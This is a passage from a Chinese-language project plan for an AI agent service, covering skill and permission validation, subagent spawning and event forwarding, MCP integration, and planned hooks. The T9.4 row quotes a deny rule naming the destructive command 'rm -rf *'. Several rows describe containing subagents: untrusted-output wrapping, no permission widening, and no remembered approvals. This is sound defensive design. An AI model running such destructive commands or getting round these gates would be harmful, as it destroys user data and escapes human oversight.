| T9.4 | skill↔permissions 交叉校验：frontmatter 的 `allowed_tools` 必须 ∈ snapshot 启用工具集；越界引用在 `make config-check` 报 error（**运行时不再授权任何权限**）。**落地**：判据从 `check.py` 搬进新 `app/config/refs.py` 并由 `ConfigSnapshot.validate()` 调用 ⇒ 越界自此与坏 YAML **同一扇门**（boot 拒启动、reload 保留旧快照且不消耗版本号、`config-check` 经装配拒绝路径报同一批 finding——措辞、`path`（`allowed_tools`/`model`）与 `source`（那条 SKILL.md 的显示路径）一字不改，变的只是谁在什么时候关门）；`_check_tool_reference` 与 `enabled`/`servers` 的派生一并搬走（agents/rules 仍走 check-time、`must_be_enabled=False` 不变），`_reference_issues` 的技能循环删除 ⇒ "这个引用合法吗"只剩一个作者。装配把 `validate` 的 **warning 折进 `snapshot.issues`**（此前算完即丢，而 T9.4 之后确实存在 warning 级判据），`dedupe` 因此从 `check.py` 上移到 `app/config/issue.py`——`ConfigStore.swap` 对每个候选还要再跑一次 `validate`，去重必须住在两边都够得着的地方。**permissions 侧的交叠**（行标题的另一半）：声明的工具被某条**不带 principal** 的 deny 规则整工具拦下（`deny glob`、`deny mcp__fs__*` 算；`deny bash(rm -rf *)` 不算——它拦的是命令不是工具）⇒ **warning 而非 error**：两个已评审文件在打架，而"规则说最后一句"本身是设计，没有非法行为发生。**运行时零授权钉死**：AST 守卫（`app/permissions/**` 不许 import `app.skills.*`、不许读 `.skills` 属性、连 `allowed_tools` 这个字面量都不许出现；engine 的向上 import 黑名单同步加 `app.skills`）+ 行为用例（把更宽的声明喂进真引擎，三工具 × 两 mode 的 `PermissionResult` 逐字段相同）。**插件技能同判**（用户选定）：越界 error ⇒ 拒启动，出口是 `plugins.yaml` 的 `enabled`（ADR-011 的运维杠杆），因为"丢掉那一条"会让能力面静默变小（§4） | 故意引用被 `tools.yaml` 关掉的工具 → config-check 非零退出。**验证**：见 [progress.md](progress.md) §2 T9.4 | ✅ |
| T9.5 | 示例 skills 2 个（`code-review`、`pdf-notes`）+ `docs/skills.md`（写法、评审清单、常见错）。**落地**：出厂技能 1 → 3 个。`code-review` 带两份附属文件（`references/checklist.md` 四轮判据、`references/finding-shape.md` 一条发现的五个字段 + 严重度词表 + 正反例），演示"主干留正文、判据按需取"与"规程会撞上一张 ask 卡"（`bash(git *)` 是 ask，正文把这件事写成预期而不是故障）；`repo-map` **只声明 host 侧只读工具**（`list_dir`/`read_file`），因此沙箱缺席时整条规程仍走得完——它是"文档步骤可复现"这一验收列的落点，也是 `pdf-notes` 的替身：抽 PDF 需要镜像里没有的 poppler（`docs/sandbox.md` 第 2 节的工具链是唯一真相源），而附属文件本就**不能在容器里执行**（§8.4），三条路都兑现不了，故本片换成不依赖工具链的第二形状，plan 原名的意图（演示"文档→笔记"）由 `summarize-file` 承担。新 `docs/skills.md`（作者视角九节）：渐进披露的成本表、一份 `SKILL.md` 的六字段与四条硬规则、`allowed_tools` 的"做什么/不做什么/会被校验什么"三张表（含 T9.4 的 error 与 warning 分级）、**工具分两层**（host 侧 vs 容器内）与附属文件能读不能执行、正文怎么写、"正文进的是指令区"及其对插件的责任、评审 12 问、常见错 10 行表、加一个技能的五步动作清单。分工按用户选定：`config/README.md` 的技能行与"一个新技能"行收缩成**运维口径 + 指针**（写法/评审/常见错只有一个作者），并顺手修掉停在 T9.2/T9.3 的两处漂移（"十三个内置工具"、`skill_load` 仍在默认关闭名单的说法）。守卫：出厂 slug 集合、`when_to_use`/`version` 齐、正文 ≤16 KiB、**正文点名的 `references/*.md` 与磁盘一致**（改文字改烂指针会被抓）、附属文件同界、`docs/skills.md` 含每个 slug 与七条锚点 | 端到端用 skill 完成一次任务；文档步骤可复现。**验证**：见 [progress.md](progress.md) §2 T9.5 | ✅ |

### M10 Subagents

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T10.1 | `subagents/defs.py`：`config/agents/<name>.md` frontmatter（name、description、tools/exclude_tools、model、max_turns、permission_mode、timeout_s）→ `AgentIndex` 进 snapshot；非法工具名/越界 model 在 config-check 报错。**落地**：新 `app/subagents/`（`defs.py` = 文件与树：文件名即地址（先判名合法再判 `name` 等于它）、正文非空且 ≤ **8 KiB**（与技能的 16 KiB 不同数：正文是子 run **每一轮**的 system prompt，技能正文只付一次）、跨根同名一文档一胜者；`index.py` = `AgentEntry{doc, origin}` + `AgentIndex`（按 name 排序且唯一，`__post_init__` 钉成结构）+ `scan_agent_index`（`config/agents` + 每个 **enabled** 插件的 `agents/`，根去重）+ `resolve_agent`→`ResolvedAgent`：**"省略即继承"的唯一作者**（model←`provider.model_name`、permission_mode←`permissions.yaml default_mode`（不是 `allowed_modes`——T7.1 关掉的 double write 不许从子代理这侧开回来）、max_turns/timeout_s←`settings.limits`；不夹取不复判））。扫描发生在 `assemble_snapshot` 内部（与 skills 同一扇门：坏 agent ⇒ 拒启动、reload 保留旧快照且不消耗版本号）。**引用完整性搬进 `app/config/refs.py::agent_reference_issues`** 并由 `ConfigSnapshot.validate()` 调用 ⇒ config-check 经装配拒绝报同一批 finding，而 `check.py` 自己的 agent 循环、`scan_agents`、`_reference_issues` 的 `config_dir` 参数一并删除（顺带修掉一处既有缺陷：`permission_mode` 的判定原先嵌在 `model` 失败分支里，模型合法而模式非法时**一条都不报**）。两种严格度是刻意的：`tools` 白名单是声明形（引用的工具须本代际启用 ⇒ 越界 error），`exclude_tools` 是护栏形（只需名字能解析）。另有两条只属于 agent 的门：`permission_mode` 被 `policy.disallow_bypass` 拦下时报**指向 policy** 的 finding（不是"不在 allowed_modes"——该改的文件不同），`max_turns`/`timeout_s` 超过 `settings.limits` 即 error（子 run 就是一个 run，没有例外档，且没有任何环节会夹取）。读面全部改接：`/capabilities` 的 agent 行与 `dump`/`report` 都读 `snapshot.agents`（rows 多 `origin`/`content_sha256`/`body_bytes` 与四个声明值），`app.api.capabilities` 的 `config_dir`/`repo_root` 参数与 `build_router` 的两个关键字随之消失（该路由器自此只是 `store.current` 的一次读），`check` 摘要多报 `N agent(s)`。守卫：`app/api`/`app/agent` 不许 import `app.subagents.*`；`app/permissions/**` 不许 import 它、不许读 `.agents` 属性、不许出现 `exclude_tools` 字面量（§8.5"声明不授权"的第二半）；栅栏仍只有一个作者（`defs.py` 复用 `read_resource_file`，该函数由 `_read_and_split` 转正、`read_frontmatter_file` 随最后一个调用者删除）。`is_slug` 上收到 `app/config/schema.py`（与 `SlugStr` 同源），`is_skill_slug` 改为薄封装| 单测：非法 tools 报错、默认值继承 settings、bypass mode 被 policy 拒（三条各有直接用例）。**验证**：见 [progress.md](progress.md) §2 T10.1 | ✅ |
| T10.2 | `task` 工具 + `spawn.py`：子 `run(parent_run_id)`、独立 context（只带 prompt）、depth/并发/wall-clock 预算护栏、`task` 默认从子工具集排除。**落地**：新 `app/agent/spawn.py`（`SubagentSpawner`：每 run 一个、实现 `app/tools/builtin/task.py` 声明的 `TaskChannel`，由 `RunAssembler.run_tools` 构造）+ 新 `app/tools/builtin/task.py`（`TaskArgs{agent, prompt≤16k}`、`TaskReport` 六态接缝值、`task_channel(ctx)` 形状检查、回灌文本与失败码映射）。**分工一句话**：assembly 仍是"一条 run 如何诞生"的唯一作者，spawn 是"一次委托意味着什么"的唯一作者——派生复用 assembly 新公开的四个件（`child_context`/`run_tools`/`release_with_run`/`retire_run`+`close_out`），不重写建 run 的顺序。子的一切出自**父的出生快照**（`ctx.snapshot.agents` + `resolve_agent`，不读盘、不读 live 代际）；子面 ⊆ 父面是**结构事实**（子的 registry 由父 registry 的 bindings 过滤后 `ToolRegistry.build` 重建）：`tools` 省略 = 继承**减去 `task`**、`tools: []` = 一个都不要、显式列表 = 申请自己的面（`task` 写了才留）、`exclude_tools` 最后减。三个预算三个作者：`MAX_SPAWN_DEPTH`=2（按 `run.parent_run_id` **链走行**得层级，不信任自己写过的 params）、`MAX_CHILDREN_PER_RUN`=4（check 与占位在同一 await-free 段）、墙钟 = `min(agent timeout_s, 父剩余预算)`（`tools.yaml` 里写 `task.timeout_s` 反而成了第三把没人交叉校验的秒表，故 `task` 声明 `self_bounded`，见 §4 那条的续跑副作用说明）。子只回答不对话：历史只有那段 brief（它的持久位置是父的 `tool_call.args_json`）、`steers=None`、**不接 approvals/questions/plans**（子的 `ask` 走 M7 fail-closed 拒绝——**T10.3 已把 approvals 接回并只留 once 档**，见下一行；`questions`/`plans` 仍不接），但 gate 与 prompt **仍读同一个 `ThreadModeStore`**（key=(user,thread,代次) ⇒ 同一条会话只有一个生效档：会话切进 `plan` 不能靠派生绕过地板；**T10.3 把保证收紧为"父子同判"而非"子永不宽于父"**——定义可声明比 thread 行更宽的档，那是评审过的文件，而 thread 的 live override 压过两者；子在 T10.2 里没有任何写这张表的通道，T10.3 接回 approvals 时也摘掉"可记住"那一档）。三条读面各加分支而不改既有语义：`RunRepo.active_for(root_only=)` 给 `/steer` 与 thread 详情的 `active_run`（子 run 没有引导队列 ⇒ 指过去就是"排队中"的谎），`submit` 的闸仍看全部 active 行；`MessageRepo.list(root_runs_only=)` 给 `_history`（喂模型的历史只含用户自己开的 run，而 `GET /threads/{id}/messages` 仍返回全部行——行是记录、历史是 per-run 的），过滤写在 SQL 里因为调用方是**分页**读的；`RunRepo.create` 带 `parent_run_id` 时不再挪 `thread.last_run_id`（只 bump `updated_at`）。system prompt 多一段 `agents` 索引（七段），成立条件与 skills 同构：本次请求 catalog 里真有 `task`，否则丢弃并留 note（`agents_index_dropped:*`）。回灌照常进 `<untrusted>`（子的输出是"读过不可信输入的模型的散文"，豁免名单加它就是 §8.5 的洞）；`TaskFailure` 只新增 `subagent_budget` 一个码，其余按 `plan.py`/`_exec.py` 的先例复用。`task` 的 enabled 位与实现同一改动翻开（六处联动：schema 默认、`tools.yaml`、两处守卫名单、`EXPECTED_*`、e2e 鉴别样本）。守卫按包分工重画：`app/api`/`app/agent` 仍禁 `app.subagents.defs`（文件与栅栏），放开 `app.subagents.index`（纯函数），并由一条新用例钉住"spawn 读索引、绝不读文件"。**不做也不预建**：子事件转发与 `subagent.*` 两帧（T10.3；本片无任何线改动，`gen-ts-check` 零漂移）、子权限请求上抛（T10.3）、进程级子 run 总数上限（配额归 T13.4，本片把"live_count 今天算上子 run"作为问题交下去）、`todo_write`/TracePanel（T10.4） | 集成：父→子→结果作为 tool_result；depth 超限被拒。**验证**：见 [progress.md](progress.md) §2 T10.2 | ✅ |
| T10.3 | `forward.py`：子事件带 `source_run_id` 汇入父流；子权限请求上抛给同一用户；父取消传播到子；**并定死子 run 与 T8.4 会话 mode 的关系**——`ThreadModeStore` 的 key 是 `(user, thread, 代次)`，子 run 与父共享同一 thread，故默认会共享同一生效档：要么显式继承（并在子被批时不悄悄改写父），要么给子一个独立作用域，二选一都得写在这里。**落地**：新 `app/agent/forward.py`（三个读者、三条规则：`joins_stream`/`owns_stream` 是 `sse._items` 的过滤与终止判据、`subagent.started/finished` 两帧由**父的 recorder** 写、`human_wait_bound` 从 interrupt 行取"这个人还会看多久"）。**汇入是读侧一个谓词，不复制行**：子的 recorder 出生即带 `source_run_id=父`（`RunRecorder` 早就有这个形参），于是 `run_id==bound or source_run_id==bound` 就够，`seq` 各归各、`event_log` 行不翻倍、depth-2 时孙汇入子那条流（根经子的卡片下钻，`run.parent_run_id` 仍是树的事实，不冗余到每行）。`source_run_id` 的语义因此从 §4 草图的"指向子 run"改口成**"指向派生它的那个 run"**＝它汇入哪条流（子的身份本来就是 `run_id`，重复一遍即一个事实两个作者）。**子只回答不对话的边界重划**：`run_tools(subagent=True)` 把 approvals **接回来**（`questions`/`plans` 仍不接线：子的通道是它回给父的报告，而 plans 是 `set_mode` 的唯一授权写者），同时以 `ToolDispatcher.remembered_approvals=False` 调通道 ⇒ `permission_prompt(remember=False)` 让行上**没有** `grant_pattern`、只 offered `once`——session grant 的 key 是 (user,thread,代次)，为一次委托点的"记住"会放宽父与该会话之后每个 run，故在写入处不可表示，`answer` 那条既有拒绝只是兜底。**人的注意力不算预算**：bound 到期时若子 `awaiting_input`+有 pending 行，父改等那一行的 `timeout_at`，parked 段计进 `TaskReport.waited_ms` → `metadata["waited_ms"]` → `ToolOutcome.waited_ms`（M8 给 `ask_user` 建的退款通道，loop 的 `waited_s` 从墙钟里减掉）；非 parked 腿才推进 `spent`，故子的**工作**时间仍 ≤ `min(timeout_s, 父剩余)`。**取消传播补耐久那一半**：子的 `CancelCheck` 沿 `run.parent_run_id` 链读位（≤ depth 上限、有环即停），所以父被别的连接取消、甚至父的 task 已不在，子仍在自己的下一个边界停下（在飞那一半 T10.2 已做）。**重启语义定死为"子树随根回收"**：`reclaim_active` 的 keep 谓词加 `parent_run_id IS NULL`（子的 park 没有可续跑的形状：persona/收窄面/brief 都随派生它的 task 消失），`reclaim_dangling` 随后 `InterruptRepo.cancel_pending_for_runs` 落 `cancelled`（`ReclaimReport.cancelled_interrupts` 报出来），`RunAssembler.resume` 对非根行回 `reason="subagent"`——恢复面仍只有一个作者，父按 T8.2 的 self_bounded 规则重派一条新子。**会话 mode 的关系选"继承"**：生效档 = 线程 live override ?? 定义声明值（`_birth_mode` 的实现即此），gate 与 prompt 读同一张表；定义的 `permission_mode` 是**起始姿态不是地板**（同一次点击对用户 run 解禁就对子解禁），地板仍只有操作者那一份（`allowed_modes`/`policy.disallow_bypass`/plan 的 write-exec 拒绝），而子没有任何写这张表的通道。**线改动**：两个新 payload model 进 `gen_typescript.WIRE`（api.ts +19 行），前端 `reduce.ts` 学 `source_run_id`（子 run 进 fold、**不进** `order`——转录是会话，fold 是记录，正是 `root_runs_only` 那条分工）并新增 `foldedRuns` 给 `knownRunIds`（子的审批卡因此属于这条 thread）；无新 EventType 值 ⇒ 三件套的表与清单是"改口"而非"加行"。**不做也不预建**：子的 resume 重建（明确拒绝，见上）、子树的 TracePanel（T10.4）、进程级子 run 配额（T13.4）、`ask_user` 上抛（子的通道是父的报告） | e2e：同一 SSE 里看到子流并在父级弹窗审批；取消父即停子。**验证**：见 [progress.md](progress.md) §2 T10.3 | ✅ |
| T10.4a | 前端**消息流内折叠子代理**（原 T10.4 的"TracePanel 侧边栏"半句，经用户改口径：不做侧边栏、不做事件时间线，只在 `task` 卡内再折叠一层）。**根因**：`GET /threads/{id}/messages` 是记录面、返回全部 run 的行，子 run 的行按 thread 级 `seq` 落在父的 task-call 行与其 `role='tool'` 结果行之间，`transcript.ts` 按 `run:<id>` 断组 ⇒ 父被劈成 `run:P`/`run:P#2`、task 调用与结果分属两组配不上对（症状："task 卡在 running、转录从子代理处断成 3 块"）。**lineage 一律从长期持久保存的数据构建**（用户定）：event 行归 T13.5 retention 裁剪，不作冷加载事实源；持久源=父 task 的 tool 行首行 `app/tools/builtin/task.py::_facts` 写的 `# subagent <name> (…, run=<child_id>)`（**四条带 run 的终态都有、refused/unavailable 都没有**，由 `test_tools_task.py::test_the_first_line_is_the_frontend_nesting_contract` 在生产者侧钉死）+ 子自己行的 `MessageView.run_id`。`deriveSubagentLineage` 先过**名字闸**（part 的 `name` 或其 call_id 配到的 tool_call part 名 == `task`，两处都拿不到就不认领，绝不按内容/位置猜），只解析 tool_result 的**首行**（`subHeaderLine` 越过空行/`<untrusted` 前缀，但**永不进子的正文**——那是不可信模型散文）。**后端零改动**：无新端点/字段、无 migration、api.ts 无漂移（538 行）；事件流只补 live 新鲜度——`collectChildren` 合并"行 ∪ fold"（父的 `delegations`、子 run 的 `parentRunId`），fold 的 `subagent.*` 帧让子的**运行中**与 `timeout` 这类父视角的收口比 tool 行的句子更新；行说 completed 而陈旧帧仍 running 时行胜，反之帧胜。`buildSubTrace` 对每个子复用**同一套** group→`finishGroup` 管道 ⇒ 孙层自然递归（visited 集防畸形 lineage 环）；`RenderedTool.sub`/`TurnItem.subs`（call 不在卡上时的卡尾兜底，非猜挂）皆可选，pre-T10.4a 调用方零改动。`MessageRow` 的 `SubBlock` 在 task 的 `<details>` 内再嵌一层 `<details>`（头：`subagent · <name> · <state> · N turns · M tool calls`，与 ProcessRegion 同 open 规则）；`TurnProcess isAnswer=false`，子的"答案"作为卡 result 已在上。顺带 `reduce.ts` 规则 2 补半：终帧到达即把**该 run 自己**仍 `streaming` 的工具卡按 `finished→completed/cancelled→cancelled/failed→failed` 收口（丢帧不许让卡永远悬挂；子的终态只收自己的卡）。**直播半的真正断点在传输层**：客户端 `sse.ts` 原先对**任意** run 的 `run.*` 终帧都收流，而 `?run_id=父` 的流上**子的 `run.finished` 先到**（子在父的 task 调用内部结束）⇒ reader 提前挂断，父的 `tool_call.completed`/最终回答/自己的 `run.finished` 全部丢线——task 卡永停 running、stop 按钮不退、子块冻在半路。修复=把服务端 T10.3 已定的 `owns_stream` 镜像到 `applyMessage`：只有 `event.run_id===bound` 的帧参与生命周期判定；同时镜像 `STREAM_END_EVENTS`（`run.finished` 即末帧；failed/cancelled 后面还有一帧 `error` 带原因，reader 等它，EOF 兜底防无 error 帧的死等）。真实 thread 数据回放验证：修复前 2746/3180 帧后断流，修复后 3180/3180 全达、父终态、子块完整。另一处诚实性修正：assistant 行已持久化而 tool 结果行未落库的窗口（一次委派的整个时长），`readParts` 的历史默认 `completed` 会让 task 卡谎报 done——有子 trace 在场且无结果行时，卡的状态以 trace 为准（streaming/cancelled/failed）。**不做**：`todo_write`（T10.4b）、侧边栏/事件时间线/`config_version` 显示、depth-2 的 live 帧（孙帧单跳 `source_run_id` 从不进根流，只在行落库后可见——成文限制非缺口）。新增**出厂示例 `config/agents/worker.md`**（默认 mode、会写文件 ⇒ "开箱即见子的审批卡"，兑现 T10.3 交下来的"示例的局限"），`SHIPPED_AGENTS` 随之二例（reader 的 exclude 形 + worker 的 inherit 形） | 单测：lineage 推导（名字闸正/负例、抬头降级、同 call 覆盖）、三分块回归（父一块卡 + 子嵌进 task）、子的 tool 行不上顶层、引导行不受影响、孙递归、环终止、live 从气泡合成、中途刷新卡不谎报 done、行 vs 帧新鲜度、卡尾兜底、`reduce` 终帧收口（含不误伤在飞子 run）、`sse` 传输归属四例（子终帧不收流、failed 后等 error 帧、无 error 的干净 EOF 算完结、只到子终帧的截断流走重连）、`MessageRow` 折叠标记；手动：真服务跑 `worker` 委派核对 live 与刷新一致 | ✅ |
| T10.4b | `todo_write` 工具（thread 级 TODO）—— **经用户明示暂缓**（"todo_write 暂时不做了"），保留占位以便日后独立推进 | 手动 + 单测（todo 状态机） | ⏸ |

### M11 MCP

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T11.1 | 依赖 `mcp` SDK；`mcp/config.py`：`config/mcp.yaml` → `MCPPlan`（stdio command+args+env、http url+headers、`requires_approval`、`enabled`、`connect_timeout_s`），secret 仅 `${env:}`。**落地**：新 `app/mcp/`（config.py 刻意不 import SDK——T11.2 的 clients.py 才碰协议面）；路径口径住 loader stage 5 的新谓词 `declared_path_problems`（与 plugins/hooks 同一扇门：boot 拒启动、reload 保旧、config-check 报同一批 finding；只审*声称*是路径的 token——`..` 段全拒、`~` 拒（exec 无 shell）、`./` 前缀与 command 里含斜杠的相对值须归一化后落在 `config/` 内；绝对值 = 宿主事实放行（与 `${env:}` 展开值不可区分，且 `*.local.yaml` 本就不经此关）；裸相对 argv 词不动，语义由 plan 携带的 `cwd=repo_root` 钉住）。`build_mcp_plan(MCPConfig, repo_root, config_dir) -> MCPPlan`：per-server 超时两层解析、disabled 留册（status 分得开"关"与"无"）、env/headers 保持 `SecretStr`（repr 安全）、`./` 声称锚成绝对；builder 对手工/插件来源的名册**复读同一谓词**（`MCPPlanError`，收集式）。见 [progress.md](progress.md) §2 | 单测：配置校验、缺 env 报错清晰、路径越界拒绝。**验证**：见 [progress.md](progress.md) §2 T11.1——新 `test_mcp_config.py` 18 例（拒绝面与"不误伤"面各自钉死：`npx -y @scope/pkg`、`0..255`、`${env:}` 绝对路径必须过） | ✅ |
| T11.2 | `mcp/clients.py`：生命周期（连接、`initialize`、`tools/list`、**结果缓存在内存**、重连退避、健康状态、lifespan 优雅关闭）；失败 server 降级为 disabled 并写 `ConfigIssue`/report。**落地**：`MCPClients`（每 server 一个 owner task：connect→`tools/list`→park（**空闲零流量**：r3.106 改判，无周期 ping，存活改为按需发现）→退避重连，`connect_timeout_s` 走 SDK session 读超时——从外面 cancel `Client.__aenter__` 会打断 anyio 自清理并留下孤儿子进程，实测教训写进代码注释；`mode="legacy"` 是决定不是默认：只有经典握手吃这个超时预算，且 M11 的协议面就是经典生命周期）；**stop 是协作式事件不是 cancel**（`__aexit__` 必须与 `__aenter__` 同任务，shield 到别的任务 anyio 直接拒——同样实测）；状态/目录只进内存（`tools(name)`/`client(name)` 是 T11.3 的全部入口）；`status()` 结构上就无 command/argv/env/header 字段（§7 脱敏靠构造），`findings()` 把降级写成 warning 级 `ConfigIssue`；reload 走 `reconcile` after-hook：plan 相等 ⇒ 连接与会话原样活着，变了/删了/关了 ⇒ 停，新/开 ⇒ 起，坏 plan ⇒ 保留旧的继续服务；lifespan：`start()` 在 serve 前（每 server 首试有界返回，坏 server 不阻塞启动），`stop()` 在 reloader drain 后（不再有 reconcile 能与拆伙赛跑）。"**r3.106 改判（空闲零流量）**：park 不再有周期 ping —— `ping` 这个 verb 在 2026-07-28 修订里已被移除（只在 `mode="legacy"` 下还发得出），且对计费远端 server 而言固定间隔探测就是与需求无关的出站流量（旧缺省 15s ⇒ 一台空闲 rostered server ~5.8k 请求/天）。存活改为**按需发现**：`call_tool` 抛异常＝传输/会话死亡（工具级失败是 `isError` 结果，不是异常），`_drop_session` 于是撤会话、撤目录、标 `degraded`、bump epoch 并唤醒 owner task 以 base 退避重建；**不重放**那次调用（`tools/call` 不幂等，会话死亡时无法断定请求是否已到达 server），异常照旧上抛给桥。身份守卫：只有关于**当前** `entry.client` 的失败才算故障，换连接期间在飞的老调用不得拖垮新会话。见 [progress-history.md](progress-history.md) §2 T11.2（原落地）与 [progress.md](progress.md) §2 r3.106（改判） | 集成：官方示例 stdio server 连上并列工具；kill 后重连（r3.106 改判后口径：**调用即探测**——kill 后第一次调用失败并触发后台重连，下一次调用落在新会话上）；**空闲会话零协议流量**（r3.106 新增守卫）；启动失败不阻塞服务。**验证**：见 [progress-history.md](progress-history.md) §2 T11.2——`test_mcp_clients.py` 原 10 例（三例验收口径全走真 SDK 子进程，fake transport 钉时序契约）；r3.106 改判后同文件 12 例，见 [progress.md](progress.md) §2 r3.106 | ✅ |
| T11.3 | `mcp/bridge.py`：`mcp__<server>__<tool>` 注册、schema 透传、结果（text/image/resource）归一化 + 截断/spill、错误→`TOOL_CALL_FAILED`、annotations(`readOnlyHint`/`destructiveHint`) → **默认权限**（不自动放行）。**落地**：`build_mcp_specs(manager, snapshot)` + `McpToolBridge`（`ToolRegistries` 的 `(version, mcp-epoch)` 缓存键由此接入——目录变了只影响**未来** run 的 registry，在世 run 持有出生那本，invariant #6）；名字 sanitize（`[^A-Za-z0-9_-]`→`_`、>64/碰撞 **drop + warning finding**，绝不静默改名——权限语法匹配的就是这个名字）；schema 经 `check_external_schema` 原样透传、坏 schema 只丢该工具；**权限矩阵**：destructiveHint⇒`kind=write, destructive=True`（处处询问）、readOnlyHint⇒`kind=read` 但 `read_only=True` **仅当** server `requires_approval:false`（声明是自述、豁免是运维批过的位——"不自动放行"的两半）、无 hint⇒`kind=network`；handler 闭包按**原始** tool 名调用、断连/异常/isError 都落 `ToolResult(ok=False)`→dispatcher 的 `failed/handler_error` 帧（无新失败码）；结果归一化成**单条文本**（dispatcher 只对摊平文本做 truncate/spill）：text 透传、image/audio/资源 blob 变具名定量占位（base64 不进 context）、文本资源内联、structuredContent 仅在无 text 块时序列化、空结果明说。SDK 2.x 属性名坑（`input_schema`/`is_error`/`read_only_hint` 是 Python 属性，alias 读不得——静默回落默认值）钉在注释与用例。见 [progress.md](progress.md) §2 | e2e：模型调用 MCP 工具拿到结果；destructive 默认询问。**验证**：见 [progress.md](progress.md) §2 T11.3——`test_mcp_bridge.py` 14 例 + `test_mcp_bridge_e2e.py` 4 例（真子进程、真审批回路、§8.5 包裹逐字节） | ✅ |
| T11.4 | `mcp/elicitation.py`：server→client elicitation 映射为 interrupt；`sampling` 明确 unsupported（返回清晰错误而非静默）。**落地**：关联问题实测定性——legacy 回调跑在 session 收包 task（contextvar 实测读不到），modern era 对经典 server 的 back-channel 直接拒——所以 **run 归属由我们垫**：`Elicitations` 按 server 持 in-flight 槽 + 锁（同 server 的 MCP 调用串行，跨 server 与 builtin 不受影响，用户已圈定此代价），回调（session task）把请求放进槽、**run task 自己**走 `raise_interrupt`（invariant #1 的等待由己方任务发起因此成立）、答案经私有 future 送回 server。form/url 两模式拍平成 `ElicitationPrompt`（bounded：消息 1024、字段 16、选项 32、url 仅 http(s)、认不出的 shape 回 ErrorData 而非空卡）；resolve 侧 `ElicitationAnswer` 按**行上存的 prompt** 校验（§7 行同步改口），expired/cancelled 一律映射为 `action:cancel` 交回 server；sampling 保持 SDK 默认拒绝（不宣告 capability，服务器收到 "Sampling not supported" 一句）。`main.py` 把通道同时接进 `InterruptAnswers`（路由半边）与 `MCPClients`（回调半边）；`elicitation` 自此从 answers 的"未接门"名单退役，questions 用例与真 app e2e 各重钉一次。前端 `interrupts.ts`/`ApprovalCard.tsx` 新增可答卡片（form 逐型渲染、required 未完前 submit 关断、URL 模式只给链接+确认/拒绝）。见 [progress.md](progress.md) §2 | e2e：elicitation 走前端审批并回填；sampling 请求返回预期错误。**验证**：见 [progress.md](progress.md) §2 T11.4——`test_mcp_elicitation.py` 13 例 + `test_mcp_elicitation_e2e.py` 4 例（真子进程、两段式 interrupt 序列、答案回达 server 的 tool 结果里） | ✅ |
| T11.5 | `GET /mcp/status` 只读端点（server/状态/工具数/last_error）+ `docs/mcp.md`（加 server 的改动清单 = 改 `mcp.yaml` + reload；信任边界；排障）。**落地**：T1.8 预留的占位字段转正——`state` 值集扩为 `not_connected/connecting/connected/degraded`（manager 的 `disabled` **折进** `not_connected`：`enabled` 位是唯一事实，状态不复述），`tool_count`/`last_error`（净化文本）来自 `MCPClients`；`mcp_status_view(store, manager)` 以 **roster 驱动行、manager 填活状态**（reload 摘掉的 server 随行消失，幽灵 entry 造不出行）。gen-ts 再生成（union 扩宽，1 行）。`docs/mcp.md` 新章：改动清单五步、§7 脱敏字段表、权限矩阵（annotations 是证词、`requires_approval` 是钥匙）、elicitation 两条明码代价（同 server 串行、人等待计入工具超时）与 sampling 明确拒绝、信任边界（stdio=service 权限、路径口径、外部输入四处消毒）、七行排障表。`config/README.md` MCP 行改写成运维口径 + 指针。见 [progress.md](progress.md) §2 | 按文档手动接入一个真实 server；status 与 report 一致。**验证**：见 [progress.md](progress.md) §2 T11.5——`test_config_exits.py` +1（join 语义：ghost 不成行、disabled 折叠、脱敏）与 e2e +2（真连接 `connected`+`tool_count=6`；`degraded`+`timed out` 文案，RAW body 反泄漏 grep）；**手动验收项（真实第三方 server）留用户** | ✅ |

### M12 Hooks + Plugins

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T12.1 | `hooks/types.py` + `bus.py`：事件枚举（SessionStart、UserPromptSubmit、PreToolUse、PostToolUse、PostToolUseFailure、PermissionRequest、PermissionDenied、SubagentStart/Stop、PreCompact/PostCompact、Stop）、matcher、outcome 合并规则（block 优先、modify 串行）、由 snapshot 构建；无 hook 时零开销 | 单测：合并优先级、matcher 命中、零开销路径 | ⬜ |
| T12.2 | `hooks/command.py`：stdin JSON / stdout JSON / exit 0·2 语义、超时（默认 10s）、`on_timeout: block\|allow`、stdout 大小限制、argv 直传不经 shell、脚本路径与可写性校验（§8.7） | 集成：阻断某工具、注入 context、两种超时策略；world-writable 脚本被拒 | ⬜ |
| T12.3 | hook 接入 loop 各挂点 + `HOOK_*` 事件 + `tool_call`/`audit_log` 记录；PreToolUse deny 时模型收到可理解原因 | e2e：`HOOK_BLOCKED` 出现在流上且模型正确解释 | ⬜ |
| T12.4 | `plugins/manifest.py` + `discover.py`：`.vanilla-plugin/plugin.json` 校验（name/version/min_service_version/skills/agents/mcpServers/hooks/tools/pythonEntryPoints）、`config/plugins.yaml` 的 enabled/trusted、资源标签归属 | 单测：版本不满足拒装、trusted=false 时忽略 entry point、manifest 引用越界报错 | ⬜ |
| T12.5 | `plugins/registrar.py` + `loader.py`：`register(registrar)` 协议（add_tool/add_hook/add_skill_source/add_mcp_server），贡献全部进 snapshot；reload = 快照替换，**在跑的 run 不受影响** | 集成：带自定义工具的 fixture 插件；reload 前后同一 run 继续且工具集不变 | ⬜ |
| T12.6 | 示例插件（command hook + skill + MCP server 声明各一）+ `docs/plugins.md`（评审清单：什么改动需要 trusted、hook 能拿到什么数据） | 端到端装配并演示 | ⬜ |

### M13 上下文管理与硬化

| ID | TODO | 验证 | 状态 |
|---|---|---|---|
| T13.1 | 精确 token 预算：按 provider usage 校准估算、`context_window` 水位、超限前预检；`settings.yaml` 提供 window/阈值 | 单测：水位单调、估算偏差 <15%（对照 usage fixture） | ⬜ |
| T13.2 | `agent/compaction.py`：阈值触发（默认 80%）+ 手动 `/compact`、保留 pinned 首条 + 最近 N 轮、摘要写 `compaction` 表 + `CONTEXT_COMPACTED`、PreCompact hook | 集成：长对话压缩后仍能正确续答；`event_log` 不被破坏 | ⬜ |
| T13.3 | tool 输出治理：per-tool 字节上限（snapshot）、spill artifact + 前端"查看完整输出"、敏感字段 redact | 单测 + 手动 | ⬜ |
